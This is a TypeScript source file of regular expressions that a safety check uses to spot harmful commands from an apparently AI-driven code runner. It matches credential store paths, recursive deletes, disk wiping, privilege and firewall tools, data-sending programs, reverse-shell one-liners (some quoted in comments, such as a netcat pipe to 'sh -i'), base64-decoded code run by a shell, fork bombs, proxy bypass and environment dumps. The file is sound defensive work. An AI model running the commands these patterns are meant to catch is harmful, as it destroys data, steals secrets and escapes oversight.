import {
  escapeRegExp,
  HOME_ONLY_FOLDERS,
  KEY_FOLDERS,
  SIGN_IN_FILES,
  SYSTEM_SECRET_PATTERNS,
  signInPattern,
  TOKEN_FILES,
} from "./secrets";

/*
 * The patterns the check for obvious harm (`badActorReason`) reads commands and texts with: data, kept apart from
 * the code that applies them (`harm.ts`).
 */

/**
 * The person's and the computer's own credential stores, by path: what `badActorReason` refuses wherever a word names
 * one. A project's own key files (`.env`, `*.pem`, `credentials.json`) aren't here: `secretRead` keeps the brain from
 * reading those, and `run_code` works with them.
 */
export const SECRET_STORE = new RegExp(
  [
    `(^|/)(${KEY_FOLDERS.map(escapeRegExp).join("|")})(/|$)`,
    `^~/(${HOME_ONLY_FOLDERS.map(escapeRegExp).join("|")})(/|$)`,
    `(^|/)(${TOKEN_FILES.filter((f) => !f.startsWith("credentials"))
      .map(escapeRegExp)
      .join("|")})$`,
    `(^|/)(${SIGN_IN_FILES.map(signInPattern).join("|")})$`,
    ...SYSTEM_SECRET_PATTERNS,
  ].join("|"),
  "i",
);

/** Folders whose files are the system's: `/usr/local` (Homebrew's, a user's own installs) and harmless devices aside. */
export const SYSTEM_DIRS =
  /^\/(etc|usr(?!\/local(\/|$))|boot|sys|proc|bin|sbin|lib|lib32|lib64|System|Library|private\/etc|dev(?!\/(null|zero|stdout|stderr|tty|fd|shm)(\/|$)))(\/|$)/;
/**
 * Windows' own folders and the programs installed for everyone, as `windowsPath` gives them (`C:\Windows`,
 * `/c/Program Files`): read from the path itself, as Git Bash's `/c` is a drive on every computer.
 */
export const WINDOWS_SYSTEM_DIRS = /^\/[a-z]\/(windows|program files( \(x86\))?)(\/|$)/;
/** What a recursive delete wipes the computer or a whole home with (any case: macOS and Windows ignore it). */
export const WHOLE_TREE =
  /^(\/+\*?|~\/?\*?|(\$\{?(HOME|USERPROFILE)\}?|\$env:(USERPROFILE|HOMEPATH|SystemDrive|SystemRoot|windir)|%(USERPROFILE|HOMEPATH|SystemDrive|SystemRoot|windir)%)\/?\*?|\/(home|Users|root|bin|boot|dev|etc|lib|lib64|opt|proc|sbin|srv|sys|usr|var|System|Library|Applications|private|Windows|Program Files( \(x86\))?|ProgramData)\/?\*?)$/i;
/**
 * A Windows drive at the start of a path: `C:` (`C:\Users`, `C:/Users`), or Git Bash's `/c` alone or before Windows'
 * own folders (`/c/Users`); elsewhere a one-letter folder stays a POSIX one (`/a/usr`).
 */
export const DRIVE =
  /^(?:[a-z]:(?=\/|$)|\/[a-z](?=\/?$|\/(Users|Windows|Program Files( \(x86\))?|ProgramData)(\/|$)))/i;

export const PRIVILEGE = /^(sudo|sudoedit|su|doas|pkexec|run0|gsudo)$/;
export const SYSTEM_TOOLS =
  /^(mount|umount|swapon|swapoff|modprobe|insmod|rmmod|kexec|visudo|passwd|chpasswd|useradd|userdel|usermod|groupadd|groupdel|groupmod|adduser|deluser|shutdown|reboot|halt|poweroff|telinit|csrutil|nvram|kextload|kextunload|setenforce|grub-install|update-grub)$/;
export const WIPE_TOOLS = /^(mkfs(\..+)?|mke2fs|mkswap|wipefs|fdisk|sfdisk|cfdisk|gdisk|sgdisk|parted)$/;
export const FIREWALL_TOOLS =
  /^(iptables|ip6tables|iptables-restore|ip6tables-restore|iptables-legacy|nft|ufw|firewall-cmd|pfctl)$/;
export const SYSTEMCTL_CHANGES =
  /^(start|stop|restart|reload|try-restart|reload-or-restart|enable|disable|reenable|mask|unmask|kill|edit|set-property|isolate|daemon-reload|daemon-reexec|poweroff|reboot|halt|suspend|hibernate|link|revert|preset|set-default)$/;
/** Programs that send what they read to another machine. */
export const SENDERS =
  /^(curl|wget|nc|ncat|netcat|socat|telnet|ssh|scp|sftp|rsync|http|https|xh|mail|mailx|sendmail|openssl|ftp|invoke-webrequest|iwr|invoke-restmethod|irm)$/;

/** A shell's network redirection and the usual one-liners that hand a shell to another machine. */
const SHELL_LITERAL = /["'`](\/bin\/)?(ba|z|da|k)?sh\b/;
export const REVERSE_SHELL: ReadonlyArray<readonly RegExp[]> = [
  [/\/dev\/(tcp|udp)\//i],
  [/\/inet6?\/(tcp|udp)\//],
  // `cat /tmp/f | sh -i 2>&1 | nc host 4444 > /tmp/f`, `nc host 4444 < f | bash > f`: a shell reading a network tool.
  // A shell's path stops at the shell's operators: run over them, each `(` of minified code would scan to its end.
  [
    /\b(ba|z|da|k)?sh\s+-i\b|\|\s*([^\s|;&<>()]*\/)?(ba|z|da|k)?sh\b(\s+-[is]\b)?\s*($|[|<>&;\d])|(^|[;&|(]\s*)([^\s|;&<>()]*\/)?(ba|z|da|k)?sh\s*</m,
    /\b(nc|ncat|netcat|telnet|socat)\b|\bopenssl\s+s_client\b/,
  ],
  [/\bsocket\b/, /\bpty\.spawn\b|\bos\.dup2\b|\bdup2\s*\(/],
  [/\bsocket\b|\bcreate_connection\b/, /\bstdin\s*=/, SHELL_LITERAL],
  [/\bsocket\s*\(/i, /\bopen\s*\(\s*STD(IN|OUT|ERR)\s*,\s*["']?[>&]/],
  [/IO::Socket/, /\b(system|exec)\b|fdopen|\/bin\/(ba)?sh/],
  [/\bfsockopen\b/, /\b(exec|shell_exec|system|passthru|proc_open|popen)\s*\(|\/bin\/(ba)?sh/],
  [/\bTCPSocket\b/, /\b(exec|spawn|system)\b|IO\.popen|\/bin\/(ba)?sh/],
  [/\bnet\.(connect|createConnection|Socket)\b/, /\/bin\/(ba)?sh/],
  [/\bnet\.(connect|createConnection|Socket)\b|require\(\s*["'](node:)?net["']\s*\)/, /child_process/, SHELL_LITERAL],
  // PowerShell's: what comes in on a `Net.Sockets.TcpClient` is run with `Invoke-Expression` (Elixir's `iex` and its
  // own `TCPClient` modules aren't it).
  [/\bsockets\.tcpclient\b/i, /\b(iex|invoke-expression)\b/i],
];
/**
 * Code it hides by encoding it, then runs: `base64 -d | sh`, `eval "$(… | base64 -d)"`, `exec(b64decode(…))`. The
 * words between a decoder and its flag stop at the next same decoder, which then reads on, as `PROXY_TEXT`'s do.
 */
const DECODE = String.raw`(\bbase64\b(?:(?!\bbase64\b)[^|;&\n])*\s(-d|-D|--decode)\b|\bxxd\b(?:(?!\bxxd\b)[^|;&\n])*\s-r\b|\bopenssl\s+(base64|enc)\b(?:(?!\bopenssl\s+(base64|enc)\b)[^|;&\n])*\s-d\b)`;
/** A command substitution a shell runs (`eval "$(`, `bash -c $(`). */
const SUBSTITUTION_RUN = String.raw`\b(eval|(ba|z|da|k)?sh\s+-c)\s+["']?\$\(`;
export const ENCODED_RUN: ReadonlyArray<readonly RegExp[]> = [
  // Piped into a shell or an interpreter that reads its program from that pipe (`| python3 -m json.tool` reads data).
  // The decode is read once, to its last flag (`(?=(…))\1` takes no other length), and the words up to the pipe stop
  // at the next decode, which reads on from there. A shell's path stops at the next pipe: run over pipes, each pipe of
  // a long run of them would scan to its end. It holds the other operators, since `| (/bin/sh)` and `|&/bin/sh` run it.
  [
    new RegExp(
      String.raw`(?=(${DECODE}))\1(?:(?!${DECODE})[^;&\n])*\|\s*([^\s|]*\/)?((ba|z|da|k)?sh|python[\d.]*|perl|ruby|node|php)\b(\s+-[\w-]*)*\s*($|[|;&)])`,
      "m",
    ),
  ],
  [new RegExp(`${SUBSTITUTION_RUN}(?:(?!${SUBSTITUTION_RUN})[^)])*${DECODE}`)],
  [/\bb64decode\b|\batob\s*\(|["']base64["']/, /(?<![.\w])(exec|eval)\s*\(|\bnew\s+Function\b/],
  [/\bfrombase64string\b/i, /\b(iex|invoke-expression)\b|\[scriptblock\]::create/i],
];
/**
 * The runner's own variables read (`$ORBIT_MCP_TOKEN`, `os.environ["ORBIT_RUNNER_HOME"]`, PowerShell's
 * `$env:ORBIT_MCP_TOKEN`, cmd's `%ORBIT_MCP_TOKEN%`), not their names in a search. Any case: Windows ignores it.
 */
export const RUNNER_VARIABLE =
  /(\$\{?|\$env:|%|environ\s*\[\s*["']|environ\.get\(\s*["']|getenv\(\s*["']|getenvironmentvariable\(\s*["']|process\.env\.|process\.env\[\s*["']|ENV\[\s*["'])ORBIT_(RUNNER_HOME|MCP_TOKEN|MCP_SOCKET)\b/i;
/** A name that starts a word: without the lookbehind every letter of a long word starts a scan to its end. */
export const FORK_BOMB = /(?<![\w:])([\w:]+)\s*\(\s*\)\s*\{\s*\1\s*\|\s*\1\s*&/;
/**
 * The proxy variables set, emptied or dropped, in a shell or in code (`HTTPS_PROXY= curl`, `del os.environ["NO_PROXY"]`).
 * The words between `unset`, `env` or `del` and the variable stop at the next `unset`, `env` or `del`, which then
 * reads on: the same texts match, and a long run of them with no variable is read once, not once from each.
 */
export const PROXY_TEXT: readonly RegExp[] = [
  /(^|\W)(https?|all|ftp|socks)_proxy["'\]]*\s*=(?!=)/i,
  /\bunset\b(?:(?!\bunset\b)[^\n;&|])*\b(https?|all|ftp)_proxy\b/i,
  /\benv\b(?:(?!\benv\b)[^\n;&|])*\s-u\s*(https?|all|ftp)_proxy\b/i,
  /\b(del|delete)\s(?:(?!\bdel(ete)?\s)[^\n;])*\b(https?|all)_proxy\b|\.pop\(\s*["'](https?|all)_proxy/i,
];
/** `NO_PROXY=…`'s value: what it sends around the proxy, fine while that is only this computer (`localhost,127.0.0.1`). */
const NO_PROXY_VALUE = /(^|\W)no_proxy["'\]]*\s*=(?!=)\s*["']?([^"'\s;&|)]*)/gi;
const LOCAL_HOST =
  /^(\.?localhost|127(\.\d+){0,3}(\/\d+)?|::1|\[::1\]|0\.0\.0\.0|[\w-]+\.local|\.local|host\.docker\.internal)$/i;
/** Code that sends its whole environment out: the dump and a network call in the same code. */
export const ENV_DUMP_CODE =
  /JSON\.stringify\(\s*process\.env\s*\)|Object\.(entries|values)\(\s*process\.env\s*\)|\bdict\(\s*os\.environ\s*\)|\bos\.environ\.copy\(\)|\b(str|repr)\(\s*os\.environ\s*\)|json\.dumps\(\s*(dict\(\s*)?os\.environ\b|\bENV\.to_h\b/;
export const NET_CODE =
  /\b(requests|urllib|httpx|aiohttp|http\.client|fetch|axios|https?\.(request|get)|socket|smtplib|Net::HTTP)\b/;

/** Whether a text sets `NO_PROXY` to send anything but this computer itself around the proxy. */
export function proxyBypass(text: string): boolean {
  for (const setting of text.matchAll(NO_PROXY_VALUE)) {
    const hosts = (setting[2] ?? "").split(",");
    if (hosts.some((host) => host !== "" && !LOCAL_HOST.test(host.trim()))) return true;
  }
  return false;
}
